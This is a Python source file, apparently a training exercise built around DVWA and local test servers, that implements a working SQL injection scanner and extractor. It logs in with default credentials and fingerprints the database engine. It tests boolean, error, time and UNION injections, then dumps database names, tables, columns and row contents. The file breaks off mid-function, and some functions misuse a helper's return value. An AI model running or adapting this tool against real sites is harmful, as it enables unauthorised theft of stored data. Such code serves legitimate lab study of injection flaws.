#! /usr/bin/env python3
 
import argparse
import requests
import os
 
# --- Colores ANSI ---
class C:
	BLUE = "\033[94m"
	GREEN = "\033[92m"
	YELLOW = "\033[93m"
	RED = "\033[91m"
	CYAN = "\033[96m"
	RESET = "\033[0m"
 
 
''' 
make clean
make up

or 

make re



admin
password
/setup.php -> "Create / Reset Database"
"Create / Reset Database" -> low
http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit
http://localhost:5000/test?id=1
http://localhost:5001/test?id=1

./vaccine.py -X POST "http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit"
./vaccine.py "http://localhost:5000/test?id=1" -o data.txt    
./vaccine.py "http://localhost:5001/test?id=1" -o postgres.txt
'''
 
 
# --- Parser de argumentos ---
# --- Ejemplos de uso con headers custom (-H) ---
# ./vaccine.py -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" URL
# ./vaccine.py -H "User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)" URL
# ./vaccine.py -H "X-Forwarded-For: 127.0.0.1" URL
# ./vaccine.py -H "Referer: https://google.com" URL
# ./vaccine.py -H "Authorization: Bearer mytoken123" URL
# Se pueden combinar varios: -H "User-Agent: Mozilla" -H "X-Forwarded-For: 127.0.0.1"


def arg_parser() -> argparse.Namespace:
	parser = argparse.ArgumentParser(description="SQL injection")
	parser.add_argument("-o", "--file", type=str, metavar="FILE", default="./default.txt",
						help="Archive file, if not specified it will be stored in a default one")
	parser.add_argument("-X", "--request", type=str, default="GET",
						help="Type of request, if not specified GET will be used")
	parser.add_argument("-H", "--header", type=str, action="append", metavar="HEADER",
						help="Custom header (format: \'Name: Value\'). Can be used multiple times.")
	parser.add_argument("url", type=str, help="Target URL")
	args = parser.parse_args()
 
	# --- Parsear headers custom ---
	# Convertimos la lista ["Name: Value", ...] en un dict {"Name": "Value", ...}
	args.headers = {}
	if args.header:
		for h in args.header:
			if ":" in h:
				name, _, value = h.partition(":")
				args.headers[name.strip()] = value.strip()
			else:
				print(f"{C.YELLOW}[WARN]{C.RESET} Invalid header format (expected \'Name: Value\'): {h}")

	print(f"Data file: {C.CYAN}{args.file}{C.RESET}")
	print(f"Request:   {C.CYAN}{args.request}{C.RESET}")
	print(f"URL:       {C.CYAN}{args.url}{C.RESET}")

	# Mostrar headers custom si los hay
	if args.headers:
		print(f"Headers:")
		for name, value in args.headers.items():
			if name.lower() == "user-agent":
				print(f"  {C.CYAN}{name}{C.RESET}: {C.GREEN}{value}{C.RESET} ✅")
			else:
				print(f"  {C.CYAN}{name}{C.RESET}: {value}")
	else:
		print(f"Headers:   {C.YELLOW}default (python-requests){C.RESET}")
 
	try:
		if args.request.upper() == "GET":
			response = requests.get(args.url, headers=args.headers)
		elif args.request.upper() == "POST":
			response = requests.post(args.url, headers=args.headers)
		else:
			print(f"{C.RED}[ERROR]{C.RESET} Unsupported method: {args.request}")
			return None
 
		response.raise_for_status()
		print(f"{C.GREEN}[OK]{C.RESET} Page responds correctly ✅\n")
 
	except requests.RequestException as e:
		print(f"{C.RED}[ERROR]{C.RESET} Error accessing page: {e}")
		return None
	
	return args
 
 
from urllib.parse import urlparse, parse_qs
 
def extract_params(url: str) -> dict:
	parsed = urlparse(url)
	params = parse_qs(parsed.query)
 
	# parse_qs devuelve listas → las simplificamos
	clean_params = {k: v[0] for k, v in params.items()}
 
	return clean_params
 
 
from urllib.parse import urlencode, urlparse, urlunparse
 
def build_url_with_payload(url: str, params: dict, target_param: str, payload: str, method: str = "GET"):
	new_params = params.copy()
	new_params[target_param] = payload
 
	if method.upper() == "POST":
		# En POST la URL queda sin query string, los params van en el body
		parsed = urlparse(url)
		clean_url = urlunparse((
			parsed.scheme,
			parsed.netloc,
			parsed.path,
			parsed.params,
			"",   # sin query string
			parsed.fragment
		))
		return clean_url, new_params  # devuelve tupla (url_limpia, body_dict)
 
	# GET: los params van en la query string como siempre
	query_string = urlencode(new_params)
	parsed = urlparse(url)
	new_url = urlunparse((
		parsed.scheme,
		parsed.netloc,
		parsed.path,
		parsed.params,
		query_string,
		parsed.fragment
	))
	return new_url, None  # devuelve tupla (url_con_params, None)
 
 
def get_response_content(session: requests.Session, url: str, method: str = "GET", post_data: dict = None) -> str:
	# Si es POST, los parámetros van en el body (post_data) y la URL queda limpia
	# Si es GET, los parámetros van en la query string de la URL como siempre
	try:
		if method.upper() == "POST":
			response = session.post(url, data=post_data)
		else:
			response = session.get(url)
		return response.text
	except requests.RequestException:
		return ""
 
 
def create_session(base_url: str, custom_headers: dict = None) -> requests.Session:
	session = requests.Session()

	# Aplicar headers custom a la sesión para que todas las requests los incluyan
	if custom_headers:
		session.headers.update(custom_headers)

	login_url = base_url + "/login.php"
 
	# 1. GET login page
	login_page = session.get(login_url)
 
	# 2. extract token
	import re
	token_match = re.search(r"name='user_token' value='(.+?)'", login_page.text)
 
	if not token_match:
		print("Failed to get CSRF token")
		return session
 
	token = token_match.group(1)
 
	# 3. login with token
	data = {
		"username": "admin",
		"password": "password",
		"Login": "Login",
		"user_token": token
	}
 
	session.post(login_url, data=data)
 
	return session
 
 
def write_header(file_path: str, url: str, method: str = "GET", custom_headers: dict = None):
	from datetime import datetime
 
	with open(file_path, 'a') as f:
		f.write("\n" + "="*60 + "\n")
		f.write(f"Scan Time : {datetime.now()}\n")
		f.write(f"Target    : {url}\n")
		f.write(f"Method    : {method}\n")
		# guardar headers custom si los hay
		if custom_headers:
			f.write(f"Headers   :\n")
			for name, value in custom_headers.items():
				f.write(f"  {name}: {value}\n")
		else:
			f.write(f"Headers   : default\n")
		f.write("="*60 + "\n\n")
 
 
def write_param_header(file_path: str, param: str):
	with open(file_path, 'a') as f:
		f.write(f"\n[PARAM] {param}\n")
		f.write("-"*40 + "\n")
 
 
 
def save_results(file_path: str, param: str, method: str, payload: str, status: str):
	with open(file_path, 'a') as f:
		f.write(f"[{status}] Parameter: {param}\n")
		f.write(f"  Method : {method}\n")
		f.write(f"  Payload: {payload}\n")
		f.write("-"*40 + "\n")
 
 
# --- NUEVO: impresión bonita ---
def print_result(param: str, method: str, payload: str, status: str):
	if status == "VULNERABLE":
		color = C.GREEN
	elif status == "SAFE":
		color = C.YELLOW
	else:
		color = C.RED
 
	print(f"{color}[{status}]{C.RESET} Param: {C.CYAN}{param}{C.RESET}")
	print(f"  ↳ Method : {method}")
	print(f"  ↳ Payload: {payload}\n")
 
 
# --- NUEVO: init session ---
def init_session(url: str, custom_headers: dict = None) -> requests.Session:
	parsed = urlparse(url)
	base_url = f"{parsed.scheme}://{parsed.netloc}"
	return create_session(base_url, custom_headers)
 
 
# --- NUEVO: boolean-based test ---
def test_boolean_sqli(session, url, params, param, file_path, method="GET"):
    # --- BASELINE ---
    base_url, base_post = build_url_with_payload(url, params, param, params[param], method)
    resp_base = get_response_content(session, base_url, method, base_post)

    # --- PAYLOADS (string-based) ---
    true_payload = params[param] + "' AND '1'='1"
    false_payload = params[param] + "' AND '1'='2"

    true_url, true_post = build_url_with_payload(url, params, param, true_payload, method)
    false_url, false_post = build_url_with_payload(url, params, param, false_payload, method)

    resp_true = get_response_content(session, true_url, method, true_post)
    resp_false = get_response_content(session, false_url, method, false_post)

    # --- NORMALIZACIÓN ---
    clean_base = resp_base.strip()
    clean_true = resp_true.strip()
    clean_false = resp_false.strip()

    # --- COMPARACIÓN ROBUSTA ---
    if clean_true == clean_base and clean_false != clean_base:
        print_result(param, "BOOLEAN", true_payload, "VULNERABLE")
        save_results(file_path, param, "BOOLEAN", true_payload, "VULNERABLE")
    else:
        print_result(param, "BOOLEAN", "N/A", "SAFE")
        save_results(file_path, param, "BOOLEAN", "N/A", "SAFE")
 
 
def test_error_based_sqli(session, url, params, param, file_path, method="GET", db_engine=None):
    # --- BASELINE ---
    base_url, base_post = build_url_with_payload(url, params, param, params[param], method)
    baseline = get_response_content(session, base_url, method, base_post)

    # --- PAYLOADS POR MOTOR ---
    if db_engine == "MySQL":
        error_payloads = [
            params[param] + "' AND updatexml(1, concat(0x7e, 'VULN'), 1) --",
            params[param] + "' OR extractvalue(1, concat(0x7e, 'VULN')) --"
        ]

    elif db_engine == "PostgreSQL":
        error_payloads = [
            params[param] + "' AND CAST('VULN' AS INTEGER) --",
            params[param] + "' AND 1=CAST('VULN' AS INTEGER) --"
        ]

    elif db_engine == "MSSQL":
        error_payloads = [
            params[param] + "' AND 1=CONVERT(int, 'VULN') --"
        ]

    else:
        # fallback genérico (por si falla detección)
        error_payloads = [
            params[param] + "'"
        ]

    # --- FIRMAS DE ERROR ---
    error_signatures = [
        "sql syntax",
        "mysql",
        "warning",
        "error",
        "psycopg2",
        "invalid input syntax",
        "conversion failed",
        "unclosed quotation"
    ]

    # --- TEST ---
    for payload in error_payloads:
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp = get_response_content(session, test_url, method, post_data)

        # 🔥 CLAVE: comparar con baseline
        if resp != baseline and any(sig in resp.lower() for sig in error_signatures):
            print_result(param, "ERROR", payload, "VULNERABLE")
            save_results(file_path, param, "ERROR", payload, "VULNERABLE")
            return

    print_result(param, "ERROR", "N/A", "SAFE")
    save_results(file_path, param, "ERROR", "N/A", "SAFE")
 
 
 
def test_time_based_sqli(session, url, params, param, file_path, method="GET", db_engine=None):
    import time

    delay = 5

    # --- PAYLOAD SEGÚN MOTOR ---
    if db_engine == "MySQL":
        payload = params[param] + f"' AND SLEEP({delay}) --"

    elif db_engine == "PostgreSQL":
        payload = params[param] + f" AND (SELECT pg_sleep({delay})) IS NULL"

    elif db_engine == "MSSQL":
        payload = params[param] + f"' WAITFOR DELAY '0:0:{delay}' --"

    else:
        print_result(param, "TIME", "N/A", "SAFE")
        save_results(file_path, param, "TIME", "N/A", "SAFE")
        return

    # --- BASELINE ---
    base_url, base_post = build_url_with_payload(url, params, param, params[param], method)

    start_base = time.time()
    get_response_content(session, base_url, method, base_post)
    baseline_time = time.time() - start_base

    # --- PAYLOAD TEST ---
    test_url, post_data = build_url_with_payload(url, params, param, payload, method)

    start_test = time.time()
    get_response_content(session, test_url, method, post_data)
    test_time = time.time() - start_test

    # --- DEBUG opcional (puedes dejarlo o quitarlo)
    print(f"[DEBUG] baseline: {baseline_time:.2f}s | test: {test_time:.2f}s")

    # --- DETECCIÓN ---
    if test_time > baseline_time + (delay - 1):
        print_result(param, "TIME", payload, "VULNERABLE")
        save_results(file_path, param, "TIME", payload, "VULNERABLE")
    else:
        print_result(param, "TIME", "N/A", "SAFE")
        save_results(file_path, param, "TIME", "N/A", "SAFE")
 
 
'''def detect_db_engine(session, url, params, param):
	import time
 
	import re
 
	# --- MySQL detection (robust) ---
	mysql_payload = params[param] + "' AND updatexml(1, concat(0x7e, database()), 1) --"
	mysql_url = build_url_with_payload(url, params, param, mysql_payload)
	mysql_resp = get_response_content(session, mysql_url)
 
	# DEBUG (IMPORTANTE ahora)
	print(f"{C.YELLOW}[DEBUG MYSQL RESPONSE]{C.RESET}")
	print(mysql_resp[:300])  # solo primeros 300 chars
 
	# detección flexible
	if "~" in mysql_resp:
		print(f"{C.GREEN}[DB DETECTED]{C.RESET} MySQL")
		return "MySQL"
 
	# --- MSSQL detection (time-based REAL) ---
	delay = 5
	mssql_payload = params[param] + f"' WAITFOR DELAY '0:0:{delay}' --"
	mssql_url = build_url_with_payload(url, params, param, mssql_payload)
 
	start = time.time()
	get_response_content(session, mssql_url)
	elapsed = time.time() - start
 
	if elapsed > delay - 1:
		print(f"{C.GREEN}[DB DETECTED]{C.RESET} MSSQL")
		return "MSSQL"
 
	# --- SQLite detection ---
	sqlite_payload = params[param] + "' AND sqlite_version() --"
	sqlite_url = build_url_with_payload(url, params, param, sqlite_payload)
	sqlite_resp = get_response_content(session, sqlite_url)
 
	if "sqlite" in sqlite_resp.lower():
		print(f"{C.GREEN}[DB DETECTED]{C.RESET} SQLite")
		return "SQLite"
 
	print(f"{C.YELLOW}[DB DETECTION FAILED]{C.RESET}")
	return "Unknown"'''
 
 
def detect_db_engine(session, url, params, param, method="GET"):
    import re

    # Paso 1: Inyectar comilla simple y leer el error (Detección por Banner/Error)
    test_url, post_data = build_url_with_payload(url, params, param, params[param] + "'", method)
    resp = get_response_content(session, test_url, method, post_data)
    lower = resp.lower()

    # --- PostgreSQL paso 1 ---
    if any(x in lower for x in ["postgresql", "pg::", "psycopg", "invalid input syntax"]):
        print(f"{C.GREEN}[DB DETECTED]{C.RESET} PostgreSQL")
        return "PostgreSQL"

    # --- MySQL / MariaDB paso 1 ---
    if "mysql" in lower or "mariadb" in lower:
        print(f"{C.GREEN}[DB DETECTED]{C.RESET} MySQL/MariaDB")
        return "MySQL"

    # --- SQLite paso 1 ---
    if "sqlite" in lower or "no such table" in lower:
        print(f"{C.GREEN}[DB DETECTED]{C.RESET} SQLite")
        return "SQLite"

    # --- MSSQL paso 1 ---
    if "sql server" in lower or "microsoft" in lower:
        print(f"{C.GREEN}[DB DETECTED]{C.RESET} MSSQL")
        return "MSSQL"

    # Paso 2: Detección activa (Fingerprinting)
    error_hints = ["error", "result columns", "syntax", "exception", "warning"]

    # --- PRUEBA CLAVE SQLITE (Tabla maestra) ---
    # Esta es la forma más fiable: si puedes consultar sqlite_master, ES SQLite.
    for cols in range(1, 6):
        nulls = ["NULL"] * cols
        nulls[0] = "'IS_SQLITE'"
        # Usamos -1' para limpiar la pantalla y ver solo nuestro marcador
        payload = f"-1' UNION SELECT {','.join(nulls)} FROM sqlite_master-- -"
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp_sq = get_response_content(session, test_url, method, post_data)
        
        if "IS_SQLITE" in resp_sq:
            print(f"{C.GREEN}[DB DETECTED]{C.RESET} SQLite (via sqlite_master)")
            return "SQLite"

    # --- PRUEBA CLAVE POSTGRESQL (Cast exclusivo ::text) ---
    pg_test_url, pg_post = build_url_with_payload(url, params, param, params[param] + "'::text--", method)
    pg_resp = get_response_content(session, pg_test_url, method, pg_post)
    if pg_resp != "" and "syntax error" not in pg_resp.lower() and pg_resp != resp:
        print(f"{C.GREEN}[DB DETECTED]{C.RESET} PostgreSQL (via ::text cast)")
        return "PostgreSQL"

    # --- SQLite paso 2: sqlite_version() ---
    for cols in range(1, 6):
        nulls = ["NULL"] * cols
        nulls[0] = "sqlite_version()"
        payload = params[param] + f"' UNION SELECT {','.join(nulls)} -- -"
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp_v = get_response_content(session, test_url, method, post_data)
        # Buscamos un patrón de versión tipo 3.x.x
        if re.search(r"\d+\.\d+\.\d+", resp_v) and not any(h in resp_v.lower() for h in error_hints):
            print(f"{C.GREEN}[DB DETECTED]{C.RESET} SQLite (via sqlite_version)")
            return "SQLite"

    # --- PostgreSQL paso 2: version() con error de CAST ---
    pg_payload = params[param] + "' AND 1=CAST(version() AS INTEGER) --"
    test_url, post_data = build_url_with_payload(url, params, param, pg_payload, method)
    resp_pg = get_response_content(session, test_url, method, post_data)
    if "postgresql" in resp_pg.lower():
        print(f"{C.GREEN}[DB DETECTED]{C.RESET} PostgreSQL (via version() cast error)")
        return "PostgreSQL"

    # --- PostgreSQL paso 3: UNION con CAST NULLS ---
    for cols in range(1, 6):
        nulls = ["CAST(NULL AS TEXT)"] * cols
        nulls[0] = "current_database()"
        payload = params[param] + f"' UNION SELECT {','.join(nulls)} -- -"
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp_un = get_response_content(session, test_url, method, post_data)
        if not any(h in resp_un.lower() for h in error_hints) and len(resp_un) > 0 and "current_database" not in resp_un:
            print(f"{C.GREEN}[DB DETECTED]{C.RESET} PostgreSQL (via current_database())")
            return "PostgreSQL"

    # --- MySQL paso 2: database() ---
    for cols in range(1, 6):
        nulls = ["null"] * cols
        nulls[0] = "database()"
        payload = params[param] + f"' UNION SELECT {','.join(nulls)} -- -"
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp_my = get_response_content(session, test_url, method, post_data)
        if not any(h in resp_my.lower() for h in error_hints) and resp_my != "" and "database()" not in resp_my:
            print(f"{C.GREEN}[DB DETECTED]{C.RESET} MySQL/MariaDB (via database())")
            return "MySQL"

    print(f"{C.YELLOW}[DB DETECTION FAILED]{C.RESET}")
    return "Unknown"
 
 
def save_db_engine(file_path: str, db_engine: str):
	print(f"{C.GREEN}[INFO]{C.RESET} Database Detected: {C.CYAN}{db_engine}{C.RESET}\n")
	with open(file_path, 'a') as f:
		f.write(f"[INFO] Database Detected: {db_engine}\n\n")
 
 
def extract_database_name(session, url, params, param, file_path, db_engine):
	import re
 
	if db_engine == "MySQL":
		payload = params[param] + "' AND updatexml(1, concat(0x7e, database()), 1) --"
		pattern = r"~([a-zA-Z0-9_]+)"
 
	elif db_engine == "SQLite":
		payload = params[param] + "' AND sqlite_version() --"
		pattern = r"([0-9]+\.[0-9]+\.[0-9]+)"  # versión
 
	elif db_engine == "MSSQL":
		payload = params[param] + "' AND 1=CONVERT(int, DB_NAME()) --"
		pattern = r"([a-zA-Z0-9_]+)"
 
	else:
		print(f"{C.YELLOW}[DATA]{C.RESET} Unsupported DB for extraction")
		return None
 
	test_url = build_url_with_payload(url, params, param, payload)
	resp = get_response_content(session, test_url)
 
	match = re.search(pattern, resp)
 
	if match:
		data = match.group(1)
 
		print(f"{C.GREEN}[DATA]{C.RESET} Extracted: {C.CYAN}{data}{C.RESET}")
 
		with open(file_path, 'a') as f:
			f.write(f"[DATA] Extracted ({db_engine}): {data}\n\n")
 
		return data
 
	print(f"{C.YELLOW}[DATA]{C.RESET} Extraction failed")
	return None
 
 
import difflib
 
 
def extract_db_name_boolean(session, url, params, param, file_path, method="GET"):
    import string
 
    print(f"{C.BLUE}[INFO]{C.RESET} Extracting DB name (boolean-based)...")
 
    charset = string.ascii_lowercase + string.digits + "_"
    db_name = ""
 
    # --- BASELINES TRUE / FALSE ---
    true_test = params[param] + "' AND 1=1 -- -"
    false_test = params[param] + "' AND 1=2 -- -"
 
    true_url, true_data = build_url_with_payload(url, params, param, true_test, method)
    false_url, false_data = build_url_with_payload(url, params, param, false_test, method)
 
    true_resp = get_response_content(session, true_url, method, true_data)
    false_resp = get_response_content(session, false_url, method, false_data)
 
    true_len = len(true_resp)
    false_len = len(false_resp)
 
    # DEBUG: verificar que los baselines son distintos
    print(f"{C.YELLOW}[DEBUG]{C.RESET} TRUE len={true_len} | FALSE len={false_len} | diff={abs(true_len - false_len)}")
 
    if abs(true_len - false_len) < 10:
        print(f"{C.RED}[ERROR]{C.RESET} Baselines too similar, boolean extraction unreliable")
        return None
 
    for position in range(1, 21):
        found = False
 
        for char in charset:
            payload = params[param] + f"' AND SUBSTRING(database(),{position},1)='{char}' -- -"
            test_url, post_data = build_url_with_payload(url, params, param, payload, method)
 
            resp = get_response_content(session, test_url, method, post_data)
            resp_len = len(resp)
 
            # Comparar por longitud: si es más cercano al TRUE baseline → char correcto
            diff_to_true = abs(resp_len - true_len)
            diff_to_false = abs(resp_len - false_len)
 
            if diff_to_true < diff_to_false:
                db_name += char
                print(f"{C.GREEN}[FOUND]{C.RESET} {db_name}")
                found = True
                break
 
        if not found:
            break
 
    if db_name:
        print(f"{C.GREEN}[DATA]{C.RESET} Database name: {C.CYAN}{db_name}{C.RESET}")
        with open(file_path, 'a') as f:
            f.write(f"[DATA] Database name: {db_name}\n\n")
    else:
        print(f"{C.YELLOW}[DATA]{C.RESET} Extraction failed")
 
    return db_name
 
 
def extract_tables_boolean(session, url, params, param, file_path, db_name, method="GET"):
    import string
 
    print(f"{C.BLUE}[INFO]{C.RESET} Extracting tables (boolean-based)...")
 
    charset = string.ascii_lowercase + string.digits + "_"
    tables = []
 
    # Baselines
    true_test = params[param] + "' AND 1=1 -- -"
    false_test = params[param] + "' AND 1=2 -- -"
    true_url, true_data = build_url_with_payload(url, params, param, true_test, method)
    false_url, false_data = build_url_with_payload(url, params, param, false_test, method)
    true_len = len(get_response_content(session, true_url, method, true_data))
    false_len = len(get_response_content(session, false_url, method, false_data))
 
    table_index = 0
 
    while True:
        table_name = ""
 
        for position in range(1, 51):  # max 50 chars por nombre
            found = False
 
            for char in charset:
                payload = (params[param] +
                    f"' AND SUBSTRING((SELECT table_name FROM information_schema.tables "
                    f"WHERE table_schema=database() LIMIT {table_index},1),{position},1)='{char}' -- -")
 
                test_url, post_data = build_url_with_payload(url, params, param, payload, method)
                resp_len = len(get_response_content(session, test_url, method, post_data))
 
                if abs(resp_len - true_len) < abs(resp_len - false_len):
                    table_name += char
                    print(f"{C.GREEN}[TABLE {table_index}]{C.RESET} {table_name}")
                    found = True
                    break
 
            if not found:
                break
 
        if not table_name:
            break
 
        tables.append(table_name)
        print(f"{C.GREEN}[TABLE FOUND]{C.RESET} {C.CYAN}{table_name}{C.RESET}")
 
        with open(file_path, 'a') as f:
            f.write(f"[TABLE] {table_name}\n")
 
        table_index += 1
 
    return tables
 
 
def extract_columns_boolean(session, url, params, param, file_path, table_name, method="GET"):
    import string
 
    print(f"{C.BLUE}[INFO]{C.RESET} Extracting columns for table: {C.CYAN}{table_name}{C.RESET}")
 
    charset = string.ascii_lowercase + string.digits + "_"
    columns = []
 
    # Baselines
    true_test = params[param] + "' AND 1=1 -- -"
    false_test = params[param] + "' AND 1=2 -- -"
 
    true_url, true_data = build_url_with_payload(url, params, param, true_test, method)
    false_url, false_data = build_url_with_payload(url, params, param, false_test, method)
    true_len = len(get_response_content(session, true_url, method, true_data))
    false_len = len(get_response_content(session, false_url, method, false_data))
 
    col_index = 0
 
    while True:
        column_name = ""
 
        for position in range(1, 50):
            found = False
 
            for char in charset:
                payload = (
                    params[param] +
                    f"' AND SUBSTRING((SELECT column_name FROM information_schema.columns "
                    f"WHERE table_name='{table_name}' LIMIT {col_index},1),{position},1)='{char}' -- -"
                )
 
                test_url, post_data = build_url_with_payload(url, params, param, payload, method)
                resp_len = len(get_response_content(session, test_url, method, post_data))
 
                if abs(resp_len - true_len) < abs(resp_len - false_len):
                    column_name += char
                    print(f"{C.GREEN}[COL {col_index}]{C.RESET} {column_name}")
                    found = True
                    break
 
            if not found:
                break
 
        if not column_name:
            break
 
        columns.append(column_name)
        print(f"{C.GREEN}[COLUMN FOUND]{C.RESET} {C.CYAN}{column_name}{C.RESET}")
 
        with open(file_path, 'a') as f:
            f.write(f"[COLUMN] {table_name}.{column_name}\n")
 
        col_index += 1
 
    return columns
 
 
def dump_table_boolean(session, url, params, param, file_path, table_name, columns, method="GET"):
    import string
 
    print(f"{C.BLUE}[INFO]{C.RESET} Dumping table: {C.CYAN}{table_name}{C.RESET}")
 
    charset = string.ascii_lowercase + string.digits + "_@.-:$"
    
    # Baselines
    true_test = params[param] + "' AND 1=1 -- -"
    false_test = params[param] + "' AND 1=2 -- -"
 
    true_url, true_data = build_url_with_payload(url, params, param, true_test, method)
    false_url, false_data = build_url_with_payload(url, params, param, false_test, method)
    true_len = len(get_response_content(session, true_url, method, true_data))
    false_len = len(get_response_content(session, false_url, method, false_data))
 
    row_index = 0
 
    while True:
        row_data = {}
 
        for column in columns:
            value = ""
 
            for position in range(1, 50):
                found = False
 
                for char in charset:
                    payload = (
                        params[param] +
                        f"' AND SUBSTRING((SELECT {column} FROM {table_name} LIMIT {row_index},1),"
                        f"{position},1)='{char}' -- -"
                    )
 
                    test_url, post_data = build_url_with_payload(url, params, param, payload, method)
                    resp_len = len(get_response_content(session, test_url, method, post_data))
 
                    if abs(resp_len - true_len) < abs(resp_len - false_len):
                        value += char
                        found = True
                        break
 
                if not found:
                    break
 
            row_data[column] = value
 
        # si no hay datos → fin
        if all(v == "" for v in row_data.values()):
            break
 
        print(f"{C.GREEN}[ROW {row_index}]{C.RESET} {row_data}")
 
        with open(file_path, 'a') as f:
            f.write(f"[ROW {row_index}] {row_data}\n")
 
        row_index += 1
 
 
def test_union_based_sqli(session, url, params, param, file_path, method="GET"):
    print(f"[INFO] Testing UNION-based SQLi on {param}")

    num_cols = detect_union_cols(session, url, params, param, method)

    if num_cols:
        payload = f"{params[param]} UNION SELECT " + ",".join(["NULL"] * num_cols) + " --"
        print_result(param, "UNION", payload, "VULNERABLE")
        save_results(file_path, param, "UNION", payload, "VULNERABLE")
    else:
        print_result(param, "UNION", "N/A", "SAFE")
        save_results(file_path, param, "UNION", "N/A", "SAFE")
 
 
def extract_tables_mysql(session, url, params, param, file_path):
	import re
 
	print(f"{C.BLUE}[INFO]{C.RESET} Extracting tables (MySQL)...")
 
	tables = []
 
	# limitamos a 5 tablas para no romper DVWA
	for i in range(0, 5):
		payload = params[param] + f"' AND updatexml(1, concat(0x7e,(SELECT table_name FROM information_schema.tables LIMIT {i},1)),1) --"
 
		test_url = build_url_with_payload(url, params, param, payload)
		resp = get_response_content(session, test_url)
 
		match = re.search(r"~([a-zA-Z0-9_]+)", resp)
 
		if match:
			table = match.group(1)
			tables.append(table)
 
			print(f"{C.GREEN}[TABLE]{C.RESET} {table}")
 
			with open(file_path, 'a') as f:
				f.write(f"[TABLE] {table}\n")
 
		else:
			break  # no hay más tablas
 
	return tables
 
 

def detect_union_cols(session, url, params, param, method="GET"):
	# Detecta el número de columnas necesarias para UNION
	# Probamos de 1 a 10 columnas hasta que no haya error
	# "result columns" es el error de SQLite cuando el número no coincide
	error_hints = ["error", "result columns", "syntax"]
	for cols in range(1, 11):
		nulls = ",".join(["null"] * cols)
		payload = params[param] + f"' UNION SELECT {nulls} -- -"
		test_url, post_data = build_url_with_payload(url, params, param, payload, method)
		resp = get_response_content(session, test_url, method, post_data)
		if not any(h in resp.lower() for h in error_hints):
			return cols
	return 1  # fallback


def extract_sqlite_version(session, url, params, param, file_path, num_cols, method="GET"):
	# SQLite no tiene database() pero sí sqlite_version()
	# Usamos UNION con el número correcto de columnas
	import re

	print(f"{C.BLUE}[INFO]{C.RESET} Extracting SQLite version...")

	# ponemos sqlite_version() en la primera columna, null en el resto
	nulls = ["null"] * num_cols
	nulls[0] = "sqlite_version()"
	union_cols = ",".join(nulls)

	payload = params[param] + f"' UNION SELECT {union_cols} -- -"
	test_url, post_data = build_url_with_payload(url, params, param, payload, method)
	resp = get_response_content(session, test_url, method, post_data)

	match = re.search(r"(\d+\.\d+\.\d+)", resp)

	if match:
		version = match.group(1)
		print(f"{C.GREEN}[DATA]{C.RESET} SQLite version: {C.CYAN}{version}{C.RESET}")
		with open(file_path, 'a') as f:
			f.write(f"[DATA] SQLite version: {version}\n\n")
		return version

	print(f"{C.YELLOW}[DATA]{C.RESET} SQLite version extraction failed")
	return None


def extract_tables_sqlite(session, url, params, param, file_path, num_cols, method="GET"):
	# En SQLite las tablas están en sqlite_master, no en information_schema
	import re

	print(f"{C.BLUE}[INFO]{C.RESET} Extracting tables (SQLite)...")

	tables = []

	# ponemos la query en la primera columna, null en el resto
	for i in range(0, 20):
		nulls = ["null"] * num_cols
		nulls[0] = f"(SELECT name FROM sqlite_master WHERE type='table' LIMIT {i},1)"
		union_cols = ",".join(nulls)

		payload = params[param] + f"' UNION SELECT {union_cols} -- -"
		test_url, post_data = build_url_with_payload(url, params, param, payload, method)
		resp = get_response_content(session, test_url, method, post_data)

		# la respuesta incluye la fila original + la UNION: buscamos el nombre de tabla
		# formato Flask: [(orig_id, ...), ('tablename', None, None)]
		# buscamos una tupla donde el primer elemento es un string de letras
		match = re.search(r"\('([a-zA-Z_][a-zA-Z0-9_]*)'", resp)

		if match:
			table = match.group(1)
			tables.append(table)
			print(f"{C.GREEN}[TABLE FOUND]{C.RESET} {C.CYAN}{table}{C.RESET}")
			with open(file_path, 'a') as f:
				f.write(f"[TABLE] {table}\n")
		else:
			break

	return tables


def extract_columns_sqlite(session, url, params, param, file_path, table_name, num_cols, method="GET"):
	# En SQLite el schema de una tabla está en sqlite_master.sql
	# Extraemos la definición CREATE TABLE y parseamos las columnas
	import re

	print(f"{C.BLUE}[INFO]{C.RESET} Extracting columns for table: {C.CYAN}{table_name}{C.RESET}")

	nulls = ["null"] * num_cols
	nulls[0] = f"(SELECT sql FROM sqlite_master WHERE type='table' AND name='{table_name}')"
	union_cols = ",".join(nulls)

	payload = params[param] + f"' UNION SELECT {union_cols} -- -"
	test_url, post_data = build_url_with_payload(url, params, param, payload, method)
	resp = get_response_content(session, test_url, method, post_data)

	# la respuesta contiene: CREATE TABLE users (id INTEGER, username TEXT, password TEXT)
	create_match = re.search(r"CREATE TABLE \w+ \((.+?)\)", resp)

	if not create_match:
		print(f"{C.YELLOW}[DATA]{C.RESET} Could not extract column definitions")
		return []

	col_defs = create_match.group(1)

	# cada columna es "nombre TIPO", separadas por comas
	columns = []
	for col_def in col_defs.split(","):
		col_name = col_def.strip().split()[0]
		columns.append(col_name)
		print(f"{C.GREEN}[COLUMN FOUND]{C.RESET} {C.CYAN}{col_name}{C.RESET}")
		with open(file_path, 'a') as f:
			f.write(f"[COLUMN] {table_name}.{col_name}\n")

	return columns


def dump_table_sqlite(session, url, params, param, file_path, table_name, columns, num_cols, method="GET"):
	# Dump via UNION SELECT col1||'|'||col2 FROM table LIMIT i,1
	import re

	print(f"{C.BLUE}[INFO]{C.RESET} Dumping table: {C.CYAN}{table_name}{C.RESET}")

	# concatenamos todas las columnas con separador | para extraerlas en una sola query
	cols_concat = "||'|'||".join(f"CAST({c} AS TEXT)" for c in columns)

	row_index = 0

	while True:
		nulls = ["null"] * num_cols
		nulls[0] = f"(SELECT {cols_concat} FROM {table_name} LIMIT {row_index},1)"
		union_cols = ",".join(nulls)

		payload = params[param] + f"' UNION SELECT {union_cols} -- -"
		test_url, post_data = build_url_with_payload(url, params, param, payload, method)
		resp = get_response_content(session, test_url, method, post_data)

		# buscamos la fila extraída: el primer elemento de la tupla UNION será el string con los datos
		match = re.search(r"\('([^']+)'(?:,|\))", resp)

		if not match:
			break

